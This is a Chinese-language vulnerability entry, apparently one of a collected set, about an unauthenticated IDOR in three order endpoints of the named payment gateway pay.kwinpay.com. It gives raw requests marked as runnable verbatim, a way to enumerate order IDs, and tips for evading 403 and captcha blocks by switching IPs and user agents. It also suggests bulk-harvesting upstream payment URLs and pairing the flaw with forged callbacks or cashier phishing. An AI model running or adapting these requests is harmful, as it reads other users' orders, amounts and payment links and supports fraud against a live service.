# kwinpay 订单状态接口无鉴权越权读取（IDOR）

## 结论

`https://pay.kwinpay.com` 的订单链路三个接口全部零鉴权：
`/api/pay/orderPage/{orderId}`（交付订单号）、`/api/pay/startPay`（可被任意人触发通道匹配）、
`/api/pay/orderStatus/{orderId}`（发订单状态 + 真实上游 payUrl）。

不校验 Cookie / Referer / visitorId。知道订单号即可跨用户、跨商户读取订单。

## 订单号格式

`XMF` + `yyyyMMddHHmmss`(14) + 6 位小写 hex，共 25 字符：
```
XMF2026110508005768250cac
```
随机部分只有 6 hex = 16.7M，配合时间戳前缀，按时间窗口可控枚举。

## 复现（原始请求，逐字可跑）

### 1. 取订单号（收银台跳转页）

```
GET /api/pay/orderPage/XMF2026110508005768250cac HTTP/2
Host: pay.kwinpay.com
User-Agent: Mozilla/5.0 (iPhone) Mobile
```
响应 200 `text/html`，标题/文案为「支付跳转」，页面 JS 内明文含：
`orderId`、`channelCode=8011`、轮询地址 `/api/pay/orderStatus/`。

### 2. 无鉴权触发通道匹配

```
POST /api/pay/startPay HTTP/2
Host: pay.kwinpay.com
Content-Type: application/x-www-form-urlencoded

orderId=XMF2026110508005768250cac
```
响应：
```
{"code":200,"msg":"已开始匹配支付通道","data":null}
```

### 3. 无鉴权读他人订单状态与上游链接

```
GET /api/pay/orderStatus/XMF2026110508005768250cac HTTP/2
Host: pay.kwinpay.com
```
响应：
```json
{"orderId":"XMF2026110508005768250cac",
 "payUrl":"https://yy.fuyoushoumi.xyz/pay/submitwap/2026110508023142464/",
 "status":"ready"}
```
（本例实际响应还带 money 字段，金额与订单一致。）

## 验证判定

- 返回体 orderId == 请求 orderId；
- payUrl 是一个此前未出现过的新上游地址，且 status=ready；
- 全程未携带任何 Cookie / Token / Referer。

三条同时成立即越权成立。**只有 orderId 回显而 payUrl 为空时不算**，先补跑步骤 2。

## 影响

读取任意订单的状态、金额、通道编码，并拿到最终上游收款页地址。属支付链路信息泄露 + IDOR，
本环境未造成资金损失，定 low。可延伸：上游 payUrl 批量抓取做通道画像；配合回调伪造/收银台钓鱼。

## 失败排查

| 现象 | 原因 |
|---|---|
| status=pending、payUrl null | 通道尚未匹配，先打 startPay，等 1–2s 重试 |
| 404 / 空体 | 订单号不是 kwinpay 侧订单号，或已过期清理 |
| 403 / 人机校验 | 换出口 IP，补完整移动端 UA，降低频率 |
| 只回 HTML 不回 JSON | 少了 `/api/pay/` 前缀或用了错的 Host |

## 关联条目

同任务 `yes-payment-query-order-number-idor`（id=582）打的是商户自建白标网关，AES-128-ECB 请求体 + 游客 session 前置；
本条是第三方网关，明文、零 session。两者端点与鉴权模型不同，互为补充。